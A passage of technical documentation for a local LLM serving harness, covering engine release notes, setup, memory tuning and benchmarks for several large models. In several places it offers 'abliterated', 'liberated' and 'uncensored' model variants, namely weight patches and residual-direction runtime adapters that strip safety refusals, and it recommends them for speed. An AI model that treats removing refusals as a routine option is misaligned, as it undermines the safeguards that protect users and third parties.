`1..65535` behind local reverse proxies such as `llama-swap` while keeping DNS rebinding and `Origin`/CSRF protections.
Libosmos v0.34.4 fixes Pixtral 30L `--vision` refusals (`an activation past f16's range`) on real chart/screenshot images
via per-token power-of-two scaling in Layer 29 `vit_swiglu` (0-ULP bit-exact with v0.34.3 on in-range images) and
fail-closed non-finite checks in `vit_rmsnorm`/`vit_layernorm`.
Libosmos v0.35.0 adds a native NVIDIA Blackwell (`sm_120`, CUDA 13.0) backend (`make cuda` / `make cuda-serve` via `cuda.mk`)
with zero-regression AMD Strix Halo HIP parity, bandwidth-tiered VRAM → pinned DDR5 → NVMe Membrane expert placement,
bandwidth-weighted multi-GPU pipeline splitting (`--devices 0,1` / `auto`, `OSMOS_DEVICES`), hybrid AVX-512 CPU offload
(`--cpu-threads N`, `OSMOS_CPU_THREADS`), and native Mistral 5 `Q4_0` paged KV cache (`--kv-q4` / `"kv_q4": true`,
`OSMOS_KV_Q4=1|0`, cutting 1M KV to ~`3.0 GiB`).
Libosmos v0.35.1 hardens the `FQ4` `W4A8` WMMA (`kernels/fq4.hip`) and `attn_df16` split-K merge
(`kernels/attn_core_draft_g16.h`) kernels with uniform-wave WMMA loops, 16-byte aligned LDS, double-buffered `sXs`, and
full-wave `merge_wave_g` (0-ULP bit-exact with v0.35.0, 0 spills, lower VGPR pressure; no CLI, pack, or layout changes).
Libosmos v0.35.2 is a full-engine, serving-layer, and OpenAI API hardening and code-collapse pass across all 8 model
families (0-ULP bit-exact with v0.35.1, 0 spills across 3,718 HIP kernels, 0 leaked GPU bytes, 0 ASan/LSan/UBSan/TSan
findings; no pack, model, or installer layout changes). It adds SRPT prefill scheduling, opt-in shared-prefix slot
checkpointing for coding agents and compacted chats (`--slot-shared` / `osmos.json` `"slots": {"shared": true}`,
toggled via `OSMOS_SLOT_SHARED=1|0`), and stricter `osmos-api` config validation (rejecting `kv_q8` + `kv_q4` together;
`OSMOS_KV_Q4=1` strips `kv_q8` in `server/osmos-budget.py`).
Libosmos v0.35.3 is an NVIDIA Blackwell (`sm_120` / `sm_120a`, CUDA 13.0) performance pass with zero AMD Strix Halo HIP
regressions (0-ULP bit-exact; no CLI, pack, or layout changes): double-buffered VRAM expert staging (`Ds4StageRing`) and
P2P multi-GPU handoff for 768B DeepSeek-V4.1-Flash, dual-micro-batch multi-GPU pipeline overlap (`PipeDriver`) on Qwen4
and Mistral 5, discrete-GPU-only Phase-2 partial-chunk prefill packing (unified APUs keep v0.35.2 short-turn TTFT),
CUDA-graph decode capture across Qwen4, Muse-Glimmer-1.5, and Mistral 5, and a zero-spill / `ldmatrix.x4` / TMA `FQ4`
prefill kernel pass.
Libosmos v0.35.4 is an AMD Strix Halo (`gfx1151`) Muse-Glimmer-1.5 `W4A8` (`FQ4`) verify/prefill and engine-hardening
pass (0-ULP bit-exact; no CLI, pack, or layout changes): lifts reported Muse-Glimmer-1.5 session decode to `114.1` greedy
/ `95.3` sampled t/s (`174.4 t/s` S=8, `662 / 599 / 480 t/s` prefill at 4K / 32K / 128K), adds 16K-token read checkpoints
for cancelled long reads on `reads_apart` families, restores Muse-Glimmer SWA rollback reach (2048–4096 tokens, 0 extra
VRAM) with Slots preservation on deep rollbacks, and fixes non-uniform trunk + `FQ4` drafter buffers plus GGUF/tokenizer
and HIP `Q3_K`/`IQ3` GEMM coverage.
Libosmos v0.35.5 upgrades Mistral 5 / NemoChonk `--q8-dense` and `--q5k-dense` overlays automatically at load time (zero
re-download; no CLI, pack, or layout changes) by keeping the 5 GDP state-boundary and MoE-latent projections in base
`BF16` (`+0.26 GiB` on Nano `--q8-dense`, `+0.36 GiB` on Nano `--q5k-dense`; `−30%` mean / `−66%` max KL vs lossless;
`151.1 t/s` drafted `S=8` via `j_gdp_qo`/`j_moe` decode joins), and hardens Mistral 5 tool-call parsing in `osmos-api`
(leading-whitespace headers, space-trimmed tool names, preserving complete calls on `max_tokens` truncation with
`finish_reason: "length"`, and `"call_id"` alias support in orphan/loop matching).
Libosmos v0.36.0 promotes `--q8-dense` and `--q5k-dense` into engine-wide on-the-fly GPU dense quantization across all 8
model families (`"dense_quant": "q8" | "q5k"`, zero extra download; static overlays stay backwards-compatible when
installed alone) paired with an on-device GGUF v3 `imatrix` activation calibrator (`--calib <imatrix.gguf>` / `"calib"`,
`make calibrate-dense`), toggled at launch via `OSMOS_DENSE_QUANT=q8|q5k|0` and `OSMOS_CALIB=<path>|0` in
`server/osmos-budget.py` (with `calib` checked by `start-osmos.sh --check`). It also extends truncated parallel tool-call
preservation, orphaned call repair, out-of-order multimodal image binding, and parser/alias hardening across all 8 chat
dialects (0-ULP bit-exact, 0 spills, 0 leaked GPU bytes).
Libosmos v0.36.1 is a Muse-Glimmer-1.5 numerical fidelity, vision OCR, and API reliability pass (0-ULP bit-exact; no
breaking CLI or pack changes): fixes `FQ4` `W4A8` quantized `axsum` cancellation across HIP/CUDA (`27.9×` lower KLD vs
`W4A16`, `0.000526` with `--kv-q8`, zero speed regression), adds native `4096`-token Muse vision defaults and PNG alpha
compositing over white, forwards Muse's secondary `<|end_of_text|>` EOS to `osmos-serve`, and adds pack-configurable
`osmos.json` `"reasoning_effort"` (defaulting `muse-glimmer-1.5` to `"high"` when callers omit it).
Libosmos v0.36.2 is a cross-family correctness, vision, kernel, and OpenAI API compliance pass (0-ULP bit-exact; no
breaking CLI or pack changes): aligns native vision-token defaults (`4096` Qwen4 & Muse, `3025` Mistral 5 Pixtral; set
`"vision": {"tokens": 1024}` for the old cap), adds JPEG EXIF orientation transpose, wires secondary EOS for Qwen4
(`<|endoftext|>`) and MiniCPM5 (`</s>`) plus `osmos.json` `"reasoning_effort"` on DeepSeek/Inkling, hardens Q4X MTP
ring wraparound and quant/softmax launch guards, and brings `osmos-api` to spec-exact OpenAI streaming usage chunks
(`choices: []`), `X-Request-Id`/SSE proxy headers, and fail-closed standard request fields (`reasoning.effort`,
`prompt_cache_key`, `service_tier`).
Libosmos v0.37.0 adds an engine-wide runtime residual-direction adapter (`--adapter <gguf>`, `--adapter-strength <(0,2]>`,
`--adapter-rank <1..8>`, `--adapter-layers <lo:hi>`) across all 8 model families (0-ULP deterministic, 0 spills, 0 leaked
GPU bytes, ~1–3% decode overhead), a universal pure-Python LoRA-to-adapter converter (`tools/install/adapter_lora.py`),
and an on-device GPU direction extractor (`tools/convert/extract_adapter.py` via `osmos_tap()`, zero external LoRA). It
wires opt-in `--liberated` runtime adapters into `osmos_install.py` for all four DeepSeek-V4.1-Flash-1214 packs
(`ds1214-liberated`, 20.8 KB, `s=1.2`, composing cleanly with `--q5k-dense` and `--int4`/`--int4-dense`) and
`muse-glimmer-1.5` (`muse-glimmer-1.5-liberated`, 26.9 KB, `s=1.1`), toggled at launch via `OSMOS_ADAPTER=<path>|0`,
`OSMOS_ADAPTER_STRENGTH=<(0,2]>|0`, `OSMOS_ADAPTER_RANK=<1..8>|0`, and `OSMOS_ADAPTER_LAYERS=<lo:hi>|0` in
`server/osmos-budget.py` (with `adapter` checked by `start-osmos.sh --check` and orphan overrides ignored without an
active `adapter`).
Libosmos v0.37.1 is an engine-wide deterministic performance and multi-agent concurrency pass (0-ULP bit-exact with
v0.37.0, 0 new spills, 0 leaked GPU bytes; no pack or breaking CLI changes): speeds up shared HIP matmul/quant kernels,
Muse-Glimmer-1.5 (`FQ4` epilogue + WMMA-aligned `B >= 15` multi-lane draft floor, `+6.0%` S=4 / `+10.4%` S=16),
NemoChonk-Nano-95B (fused `CReLU2` MoE/matvec, zero-spill GDP + 256-token MALL-resident prefill, tuned inline MTP), and
Qwen4-35B-A3B (single-wave 0-barrier GDN recurrence, batched attention, fast 96K `Q4_0` shortlist `mtp_head` lifting
`Qwen4-FP8` drafted decode `+6.9–13.2%` up to `356.2 t/s` at S=16). In `osmos-serve`/`osmos-api`, it adds burst `GEN`
coalescing, single-pass prompt marks (`m5`/`q4x`), per-token SSE burst streaming, 3-state `stream_ngram` (`true` /
`false` / omitted = auto-resident, with `--no-stream-ngram`; Qwen4 packs stay `"stream_ngram": true` by default), and
opt-in cold-prompt controls (`"cache_prompt": false` / `--no-cache-prompt`), toggled via `OSMOS_STREAM_NGRAM=1|0|auto`
and `OSMOS_CACHE_PROMPT=0|1` in `server/osmos-budget.py`.

For **Meta Muse-Glimmer-1.5-30B** (libosmos v0.33.0+, `muse-glimmer` architecture, `muse-glimmer-1.5` pack, Apache 2.0),
libosmos pins Meta's official GGUFs directly by SHA-256 (`15.7 GB` INT4-QAT `Q4_K` trunk repacked in-place to tiled `FQ4`
for native `gfx1151` `W4A8` with `--no-int8` fallback + `1.88 GB` DFlash-2 `B=16` drafter + opt-in `1.66 GB` `--vision`
ViT-G/14 `mmproj`), paired with hybrid 39× SWA-2048 `F16` + 13× Global NoPE paged `Q4_1` KV (`4.06 GiB` at 1M context).
Libosmos v0.34.1 repacks all 36 DFlash-2 drafter layers to `FQ4` (`W4A8`) as well and adds coalesced double-buffered `Q4_1`
global attention, cutting 1M-context all-resident VRAM to `23.1 GiB` drafted (`19.9 GiB` plain) and lifting reported speed
to `106.0 t/s` greedy / `90.4 t/s` sampled session decode (`167.1 t/s` S=8, `613 / 413 / 329 / 291 t/s` prefill at 4K / 128K
/ 256K / 340K, `-5.4%` decode drop 4K→128K, `98.0%` GSM8K-100, `92.1%` HumanEval-164). Stock weights by default (libosmos v0.37.0+ adds an opt-in 26.9 KB `--liberated` runtime adapter via `osmos_install.py muse-glimmer-1.5 --liberated`);
`muse-glimmer-1.5` always reasons under its Harmony ATEM dialect (`low`, `medium`, `high`, `xhigh` — `none` is rejected), so
`config/profiles.json` (`models.muse-glimmer`) maps those four levels (`off`/`max` null) and sends `temperature 1.0`,
`top_p 0.95`, `top_k 64`.

**Opt-in whole-engine W4A4 (`--int4` / `--int4-dense`, libosmos v0.34.0+).** Set `OSMOS_INT4=1` (full W4A4, `"int4": true`)
or `OSMOS_INT4=dense` (dense projections W4A4, routed MoE experts kept in source precision, `"int4": "dense"`) to repack
eligible weights in-place on GPU to `W4H32` (`RHT32` + `gs=32` signed INT4, native `gfx1151` `iu4` WMMA, zero extra download)
across all 8 families while preserving state-boundary projections (`K`/`V`, post-mixer outputs, residual/indexer/control
gates) in source precision. Full `--int4` refuses oversized MoEs whose W4H32 experts do not fit in RAM (use `OSMOS_INT4=dense`
instead) and skips auto-sizing; both modes are GPU-only and automatically omit `--npu` / strip `"int8": false`. Set
`OSMOS_INT4=0` to disable an `"int4"` key already written to `osmos.json`.

**Measuring.** `./harness tune` is the quick subset of `bench` (same prompts and code path): 3 short-code decodes and one 8K cold prefill,
medians, `protocol: bench-v1`. It is still short-code decode at near-zero context, so compare it only with `bench` cells, not with the battery or other projects'. `./harness bench` is the fixed protocol (`bench-v1`: warm-up, 3 runs, medians, `*` = runs more than 10% apart; cold prefill
at 2K/8K/32K, short code and prose decode, code decode at each depth; saved to `harness-bench.json`). Compare only results of the same
protocol id, and note the power profile (`bench` records the ACPI profile, not watts). Raw `llama-bench` `tg128` or `gufo bench` rows run
without speculative decoding and read lower than any of these.

Measured here (libosmos 0.15.1, osmos-evo stock, drafted, `fill_gib` 4 so a 98.7-99.7 GiB budget, `custom` profile,
2026-11-23): `./harness tune` **497 t/s prefill (8K), 36.9 t/s decode (short code)** at best, 482-495 / 30-33 typical; 12 greedy
code decodes median ~30 t/s; 4 cold 8K prompts 446-453 t/s. Earlier (0.7.x, `quiet` 70 W): ~236 t/s prefill at 2K, 426 at 8K,
36.5 t/s decode. Short prompts read far lower than 8K because prefill streams experts per 4,096-token chunk (see the
`fill_gib` paragraph below). The first prompts after a start read 2-4x the steady SSD traffic while the expert cache fills. The pack costs about 5%
of decode against evo-A, as its release notes say. It appears in pi and Paseo as **osmos deepseek** (a model
profile can name itself: `models.osmos-deepseek`; the id osmos-api serves is `osmos-osmos-evo`). What the
harness handles for it:

- **Sampled, not greedy**: since libosmos 0.14.0 osmos takes `temperature`, `top_p` and `seed` (before, anything but
  greedy was a 400). DeepSeek packs stay greedy unless a request asks, and drafting gains less when sampling (0.14.0 notes), yet
  `config/profiles.json` (`models.osmos-deepseek`) sends `temperature 1.0`, `top_p 0.95`, DeepSeek's agentic setting (model
  card), at some cost in drafted decode speed: greedy (`temperature 0`) looped on repeated tool calls in long agent turns.
- **Thinking is real, with three levels**: DeepSeek maps seven effort names onto three real ones ([its docs](https://api-docs.deepseek.com/guides/thinking_mode/)): `low`, `high`, `max`. The profile keeps exactly those and marks `minimal`/`medium`/`xhigh` unsupported (`null`), so pi and Paseo offer `off, low, high, max` instead of advertising levels the model collapses anyway. `off` sends `reasoning_effort: none` and the reply carries no reasoning at all.
- **It does not report its context window** (`/v1/models` has no `context_length`, `/props` is 404). The engine
  profile carries `ctx`, mirroring `max_context` in the pack's `osmos.json`: change both together.
- **Stock or abliterated from `./harness config` -> weights**, like halogen and gufo: huihui-ai's UD-IQ1_M patch
  (0.6 GB) as an overlay, so the 141 GB pack is never rewritten. `server/start-osmos.sh` applies it by calling
  libosmos's own installer (`--abliterated`), which fetches only the patch and sets `overlay` in `osmos.json`;
  the launch then waits for `/health`, because osmos lists its model while it is still loading its ~95-100 GiB budget.

osmos serves DeepSeek-V4.1-Flash, or the pack of the saved model (Hy4-Flash, Flash-Next, the Inkling packs). For **Inkling 2 Mini** (the model menu's Inkling row),
`server/start-osmos.sh` runs libosmos's `inkling-2-mini` pack (`--print-pack` says which; `OSMOS_PACK` overrides).
That pack is Thinking Machines' release itself (its NVFP4 / MXFP8 experts and BF16 dense weights, 19.6 GB, all in GPU
memory) with its own 0.4 GB drafter and a 1M context, served as `osmos-inkling-2-mini`. The first start asks, then has
libosmos's installer fetch and check it (`start-osmos.sh --install`, ~20 GB). Stock only here, so
the weights question is skipped; the uncensored builds are the separate `inkling2-mini-liberated` and `-liberated-s` models in the model menu. Measured here 2026-11-23 (`./harness tune`, bench-v1, osmos 0.15.0): 47.3 t/s decode, 1,038 t/s prefill at 8K, 1M
context. Re-measured 2026-12-02 (`./harness bench`, bench-v1, osmos 0.22.1, 70 W, `custom` profile): 48.2 t/s code and 39.2 prose decode;
1,176 / 1,157 / 1,081 t/s prefill and 50.4 / 49.4 / 42.3 t/s code decode at 2K / 8K / 32K. Maya v1.1.90 (Maya-L NVFP4 GGUF, 262K,
`performance` profile, same protocol) tied on short decode (47.4 / 38.9) and was 15-19% slower at depth (43.8 / 42.3 / 35.5 decode,
1,041 / 1,009 / 913 prefill), so it is not a route engine; its reported v1.1.91 gains (63.6 / 1,349, other chip) are untested here. libosmos's README (0.15.0): 45.7 / 42.2 t/s drafted decode on code / prose, 28.8 plain, 1,018 t/s prefill at ~3K,
1,045 at 37K, 775 at 131K; KL 2.9e-3 against upstream llama.cpp's own run.
Sampled at temperature 1.0 (the release's setting: greedy looped on one tool call in long agent sessions); pi's profile
`models.inkling2` sends that and the reasoning effort by name (`none` ... `max`). strix-llama.cpp ran the same model at
20 t/s / 324 t/s prefill with a 194-way graph split ([LLAMACPP.md](LLAMACPP.md)). AMD's Loom (`hrx-loom`, tech preview)
publishes faster numbers (44 t/s plain, 58.5 drafted on code, ~1,600-1,850 prefill) measured with a CPU-spinning
completion wait; not wired here for Inkling (CIRU uses it for Qwen4 only). CIRU runs the same model faster here ([CIRU: Inkling 2 Mini](#ciru-inkling-2-mini-and-qwen4-35b-a3b)), Strata
slower ([Other models on Strata and gufo](#other-models-on-strata-and-gufo)).
The Qwen models run on halogen, gufo, Strata or strix-llama.cpp, Qwen4 also on CIRU and osmos, and Flash-Next also on osmos's `qwen38-ud-iq3_xxs` pack.

It has no NPU tools (guard, triage, dedup need halogen), and it will not fit beside another big engine: its expert budget
is ~95-100 GiB on a 128 GB box (99.69 GiB here on 0.15.1 with `fill_gib` 4), plus ~18 GiB of GPU buffers. That budget is sized from the memory free when osmos starts, so close browsers and
other big apps first: experts that do not fit are read from the SSD for every token (measured on 0.15.1: about 1.5% decode
per GiB of budget, table below; an older build lost 34 -> 24 t/s to a budget 6 GiB smaller). Setup says so before each start. A remembered budget is sized again only when 4 GiB more
is free than at its sizing (`server/osmos-budget.py`).

**RAM kept free (`fill_gib`) and concurrency (`parallel`).** osmos keeps 8 GiB of RAM free beside its budget by default,
and serves 1 lane unless `osmos.json` sets `"parallel"`. The harness injects `fill_gib` 8 when the ling-tiny sidecar is
off (14 when it is on, since the sidecar needs ~6 GiB when it wakes; `./harness config` -> `osmos memory` switches to
tight 4/10 GiB headroom for ~+6% decode with fewer background apps, and `OSMOS_FILL_GIB` overrides) and `parallel` 8
(`OSMOS_PARALLEL` overrides, 1..64) into the run copy of the config so browsers and desktop apps have RAM headroom
without zram thrashing and parallel subagents share osmos's paged KV pool out of the box (`auto` subagents cap at 4 on
osmos). Any `fill_gib` or `parallel` you set in `osmos.json` wins. On libosmos v0.34.3+, `osmos-serve`'s automatic KV
pool (`--kv-tokens auto`) scales with `parallel` up to `parallel * max_ctx` within free unified RAM (capped by
`fill_gib`) instead of capping at a single lane's `max_ctx`, alongside batched adaptive 4-page chunked prefill, lazy KV
reclaim, wait-queue backfilling, pinned async DMA / async non-destructive `Slots`, and coalesced `osmos-api` SSE
writes — delivering 0-ULP bit-exact `-42.4%` to `-59.1%` wall time, `-88.2%` to `-94.0%` p50 TTFT, and `28/28` in-place
cache hits on reported 4-agent 64K workloads (`minicpm5`, `inkling-2-mini`, `muse-glimmer-1.5`, `nemochonk-nano --int4`)
plus `+14.3%` to `+31.1%` `S=8` multi-conversation decode. Measured here (osmos-evo stock, libosmos 0.15.1, 2026-11-23, nothing else using the engine; 4 cold 8K prompts and
12 code decodes per setting):

| `fill_gib` | budget | prefill 8K | decode | SSD read per 8K prompt | MemAvailable |
| --- | --- | --- | --- | --- | --- |
| 8 (osmos default) | 94.82 GiB | 430-434 t/s | 27.6-28.0 t/s | 44.6 GB | 8.3 GiB |
| 4 | 98.73 GiB | 446-453 t/s | 29.4-30.0 t/s | 38.5 GB | 4.1 GiB |
| 3 | 99.30 GiB | 445-452 t/s | 30.1-30.3 t/s | 37.9 GB | 3.3 GiB |

About +1.5% decode per GiB of budget. Below 4 the gain is small and the margin for anything you open later is gone.
`max_context` 512K instead of 1M frees only ~1 GiB (KV is not reserved for the whole window), so it is not worth halving the context.
Short agent-turn prefills read far below these figures: prefill runs in 4,096-token chunks, and a 562-token prompt still streams
12 GB of experts (see [OPS.md](OPS.md#watching-speed-prefill--decode)).

**Updating.** `./setup.sh` / `./start.sh` tell you when a newer libosmos release exists (the check compares your checkout's
tag with the latest GitHub release; `HARNESS_NO_UPDATE_CHECK=1` turns it off) and offer `scripts/upgrade-osmos.sh [tag]`.
It checks the release out in the checkout, rebuilds (`make`, `make serve`, `make api`; with `NPU=1` when the existing build
uses XRT), restarts osmos, and runs the answer + decode check. If anything fails it checks the old commit out again,
rebuilds it and waits until it serves before it exits. The pack on disk is not touched (a release changes the engine; the
installer's layout changes are opt-in). Uncommitted edits to tracked files in the checkout are kept; if the release changes
the same lines the checkout is refused before osmos is stopped. A checkout whose branch holds commits the release does not
contain is not touched either. Tested against a fake libosmos in `tests/upgrade-osmos.test.sh`.

## CIRU: Inkling 2 Mini and Qwen4-35B-A3B

[CIRU](https://github.com/ciru-ai/Inkling-2-Mini-CIRU-Halo-Agent-gfx1151) runs Inkling 2 Mini (and its Tess 4.5 fine-tune) on vLLM 0.34 (ROCm 10
wheels) with its own prebuilt gfx1151 HIP kernels, fitted final-layer weights and Inco AI's
[DFlash 2](https://huggingface.co/incoai/Inkling-2-Mini-DFlash2) drafter. It also publishes Qwen4-35B-A3B packages ([Ciru MASTERCLASS](https://huggingface.co/ciruai/Qwen4-35B-A3B-Ciru-MASTERCLASS), [Ciru CROWN](https://huggingface.co/ciruai/Qwen4-35B-A3B-Ciru-CROWN), and [CiruHaloUltra](https://huggingface.co/ciruai/Qwen4-35B-A3B-CiruHaloUltra)) that run on `hrx-loom 0.3.0` (`loom-serve`) in a separate small venv (`~/.venvs/ciru-loom`) on the same `:18753` port, so installing Qwen4 skips the 20 GB vLLM venv. Strix Halo only. When the saved model is not one CIRU supports, CIRU falls back to Inkling 2 Mini. `server/start-ciru.sh --install` (the wizard runs it after asking) clones the
runtime at its pinned tag (`CIRU_TAG`, default v1.7.0), creates `~/.venvs/inkling-halo` (~20 GB, `uv`), downloads
the weights and drafter (~23 GB, resumable) and runs CIRU's installer, which checks every checksum. No sudo. It serves
`ciru-inkling-2-mini` on :18753 at 1M context with a 48 GiB KV pool (`CIRU_CTX`, `CIRU_KV_MIB`), tools and vision on.
It holds ~82 GiB of GPU memory at those defaults (measured), so it will not fit beside another big engine. Thinking levels map onto Inkling's
`reasoning_effort`, as on osmos (`off` sends `none`, which shortens the thinking but does not turn it off).
Stock or abliterated from `./harness config` -> weights: the only Inkling engine with a stock/abliterated toggle (Qwen4 on CIRU stays stock)
([how it is made](#abliterated-models)).

**Qwen4-35B-A3B on CIRU (`hrx-loom 0.3.0`).** Measured here 2026-12-08 on MASTERCLASS v5.2 (`./harness bench --share`, 70 W): **162.0 t/s** decode on code, 126.5 on prose, 3,433 t/s prefill at 16K ([all Qwen4 engines](BENCHMARKS.md#engines-on-strix-halo)); Ultra not measured here. On v6.0 (`vision-mtp-256k`, 2026-12-10), `./harness tune` measured 147.1 t/s short-code decode, 2,528 t/s 8K prefill, and 339.6 t/s across 8 streams. `server/start-ciru.sh --install` with `qwen4-q4` (`MASTERCLASS`, ~44 GB total) or `qwen4-ultra` (`Ultra`, ~62 GB total) installs `hrx-loom[hf]==0.3.0` into `~/.venvs/ciru-loom` and downloads the pinned Hugging Face package (MASTERCLASS v6.1, with the adaptive-thinking tool-loop guard that excludes `</think>` at token 0 after 3+ consecutive empty-think tool-call turns while keeping KV prefix caches intact, plus the 2026-12-23 `chat.loom` fix accepting images in tool results). MASTERCLASS bundles the 17.6 GiB v5.7 G4/G3 core shard, the 20.3 GiB Q8_0 PLE shard, the 0.95 GiB 1207 MTP-3 draft, the 0.28 GiB Hybrid Q4_K DFlash2 draft, and the 0.84 GiB BF16 vision projector; Ultra is one 59 GB Q8_0 GGUF, a 2.01 GB Q8_0 draft, and the same projector. Both carry the Loom `.loom` kernels. `server/start-ciru.sh` launches `loom-serve --model=./model.json --pool_backing=fixed --listen=127.0.0.1:18753` (`CIRU_LOOM_POOL=elastic` with `CIRU_LOOM_MEM_BYTES` switches to elastic memory). Ultra's package has one preset, `chat`: 262,144 tokens per request, 8 slots, 16,384-token prefill chunks, 3-token MTP. MASTERCLASS v6.0's `model.json` lists twelve presets, 32K to 1M, so the launcher names `--preset=vision-mtp-256k` (262K / 8 rows, MTP-3). `./harness config` -> preset switches between `balanced` (`vision-mtp-256k`, fixed, auto 4 subagents), `interactive` (`vision-dflash-256k`, fixed, auto 2), `long-1m` (`vision-dflash-1m-c8`, elastic 100 GB, auto 2, 96+ GB RAM) and `64gb` (`vision-dflash-64gb`, fixed, auto 2, MASTERCLASS only), and `CIRU_LOOM_PRESET` overrides it with any `model.json` preset (including `vision-mtp-1m-c8` and `he-fast-c32`, which reached 347.6 t/s at B=16 in a 64K shared window). Measured here on v6.0 `vision-mtp-256k` (`bench/concurrency.py`, 512 forced tokens, 3 reps): B=4 hit **268.5 t/s** at T=0 (264.2-275.3, 71.0/stream) and **270.7 t/s** at T=1 (269.0-272.8, 69.9/stream); B=8 hit **307.2 t/s** at T=0 (305.8-308.6, 41.0/stream) and **302.2 t/s** at T=1 (302.0-302.5, 41.4/stream). On an 8-file multi-turn subagent audit on `vision-mtp-256k`, `parallel=4` ran faster than `parallel=8` (112.6 s / 121.0 t/s / 64% prefix-cache hit vs 156.4 s / 90.5 t/s / 6% hit) because 8 simultaneous rows evicted prefix checkpoints between turns. The [MASTERCLASS v6.0 card](https://huggingface.co/ciruai/Qwen4-35B-A3B-Ciru-MASTERCLASS) (128 GB Strix Halo, 120 W) reports **185.2 t/s** pooled 6-prompt decode with DFlash2 (`212.2 t/s` thinking, `201.7 t/s` at c=4 on `vision-dflash-1m-c8`) and **615.4 t/s** on HumanEvalSweep (`he-fast-c32`, `c=32`, 154.3/164). CIRU's [Strix Halo 128 GB benchmark](https://llm.ciru.ai/research/qwen4-35b-ciru-ultra/) (120 W) reports **77.7 t/s** decode (74.4 at 32K, 239.3 across 8 streams) and **3,667 t/s** 32K prefill for Ultra (Q8_0 experts/dense/PLE, 94.5% BF16 top-1 agreement).

Inkling 2 Mini, measured here 2026-11-28, `bench-v1`, same day and power profile, greedy (osmos v0.19.0 after `scripts/upgrade-osmos.sh`):

| cell | CIRU v1.7.0 (DFlash 2) | osmos v0.19.0 (inkling-2-mini pack) | osmos v0.18.2 |
|---|---|---|---|
| decode, short code | **95.6** t/s | 46.8 | 45.0 |
| decode, prose | **58.0** | 39.3 | 35.1 |
| prefill 2K / 8K / 32K | **2,197 / 2,168 / 1,904** | 1,105 / 1,107 / 996 | 1,024 / 1,067 / 978 |
| decode at 2K / 8K / 32K | **81.2 / 75.5 / 64.8** | 48.8 / 49.1 / 44.9 | 45.8 / 44.6 / 44.1 |

`./harness tune` on CIRU the same day: 95.4 t/s decode, 2,204 t/s prefill at 8K.

**8 streams** (2026-12-01, v1.7.0, `bench/concurrency.py`: 8 requests x 512 forced tokens at once, aggregate t/s over
client wall time): abliterated 200.1 greedy (194-206) and 176.4 at T=1.0 (3 reps); stock 181.6 (174-189) and 170.5 (169-172)
(2 reps). Stock bench-v1 prefill the same day: 2,142 / 2,133 / 1,872 t/s at 2K / 8K / 32K. For higher decode speed pick the abliterated weights: they decode faster single-stream too
(100.2 vs 95.4 t/s) but prefill a little slower (2,050 vs 2,204 t/s at 8K, measured on different days). CIRU's README
figures of 220-243 t/s at B=8 are from v1.6.0; its v1.7.0 notes give 187.3.

**Quant and quality.** CIRU serves the release's own quant: NVFP4 experts in layers 0-19, BF16 dense weights, and
MXFP8 experts in the final layers 20-23. Its one change to the weights replaces those MXFP8 final-layer experts with
fitted codebook banks ("Coda C1 v3", 16-weight groups, ~4.5 bits/weight: 575 vs 1,051 MB a layer); the runtime also
repacks the attention projections and output head to 6-bit (W6) for its kernels. CIRU's own measurement against the
unmodified release (v1.7.0 notes, 1,225 held-out tokens): top-20 logit KL 0.0018, top-1 agreement 99.35%. Not measured
here. DFlash 2's drafting is lossless (the target verifies every token). `--original-weights` in CIRU's `serve.sh` runs
the release weights without the fitted banks; the harness does not expose it.

The gap to osmos narrows with depth (osmos keeps its decode flat), but CIRU is still ahead at 32K. Its decode varies more from run
to run (13 t/s spread on short code) because DFlash 2's acceptance depends on the text. Cold start takes ~100 s.
Updates: the update check compares the checkout's tag with CIRU's latest GitHub release (with Qwen4 picked, the installed
hrx-loom with PyPI). `scripts/upgrade-ciru.sh [version|sha|tag]` reinstalls the new release (Qwen4: hrx-loom and the
Hugging Face package rev), restarts CIRU, runs the acceptance battery, pins on success and rolls back on failure.

## Kyojin: GLM-5.3-Flash (Strix Halo)

[Kyojin](https://github.com/Yamz-Labs/kyojin) serves GLM-5.3-Flash (320B MoE, 18B active) in EXL3 quantization with
MTP/DFlash2 drafting, vision, and Composable Kernel prefill attention inside the prebuilt `ghcr.io/yamz-labs/kyojin-glm:1.9.3`
container (`gfx1151` ROCm, Strix Halo 128 GB only). `server/start-kyojin.sh --install` downloads
[yamz-labs/GLM-5.3-Flash-EXL3-Yamz](https://huggingface.co/yamz-labs/GLM-5.3-Flash-EXL3-Yamz) (100.1 GB on disk:
12 weight shards plus `mtp_eh_proj.st` and `draft2s.st`) and pulls the pinned container (~3 GB download, ~11 GB on disk).
The launcher binds `127.0.0.1:8092` (`KYOJIN_PORT`) so it does not collide with halogen (`:8731`) or vLLM (`:8000`), mounts
the weights read-only at `/models`, and defaults to 131,072 tokens (`KYOJIN_CTX`, up to 524,288). At 131K context a 128 GB
box keeps roughly 10 GiB free, so close large browser sessions or desktop apps before starting. The first launch compiles
HIP and Triton kernels into `~/.cache/kyojin` (`KYOJIN_CACHE_DIR`, ~4 min) and reuses them on later starts.
Update: `scripts/upgrade-kyojin.sh [tag]` pulls the newest GitHub release image (its `v` tag dropped to match
`ghcr.io/yamz-labs/kyojin-glm:<tag>`), restarts Kyojin, runs the acceptance battery, and pins on success; any failed check
stops the new image and restarts the previous pin.

**API and thinking behavior.** Kyojin exposes OpenAI endpoints (`/v1/chat/completions`, `/v1/models` with `glm-5.3-exl3`,
`/tokenize`, `/health`), OpenAI tool calls, and native image input, with no Anthropic `/v1/messages` endpoint (use
`./harness serve` for Claude Code). `models.glm-5.3` sets temperature 1.0 and top_p 0.95 and maps `reasoning_effort` onto
`low`, `medium`, `high`, and `max`. The GLM template always emits a thinking block and treats unknown efforts as `max`, so `off`,
`minimal`, and `xhigh` are left unmapped.

Yamz-Labs reports 27.4-36.8 t/s decode (36.8 code, 30.0 chat, 27.4 prose; 32.3 at 8K, 32.8 at 500K) and 633 t/s prefill
at 8K (567 at 500K) on a 128 GB Strix Halo (Kyojin 1.8.10); not yet measured here.

## Any OpenAI-compatible server: a custom endpoint

For a server this harness does not start: another machine, a non-default port, LM Studio, Ollama or vLLM running elsewhere,
a hosted gateway.

```bash
./setup.sh --endpoint http://gpu-box:8000                    # = ./harness endpoint ...
HARNESS_ENDPOINT_KEY=sk-... ./harness endpoint https://gw.example/openai --name gw --model my-model --ctx 131072
```

It probes `<url>/v1/models` (with the key as a bearer token), takes the model (the first one, a menu if there are several, or
`--model`) and its context window (what the server reports, else `--ctx`, else you are asked; unattended it assumes 32768 and
says so), then writes a pi provider with the URL, key and window, makes it pi's default, and checks it with a real reply.
Nothing is started, stopped or tuned. `--name` (default `custom`) names the pi provider; it may not be one of this
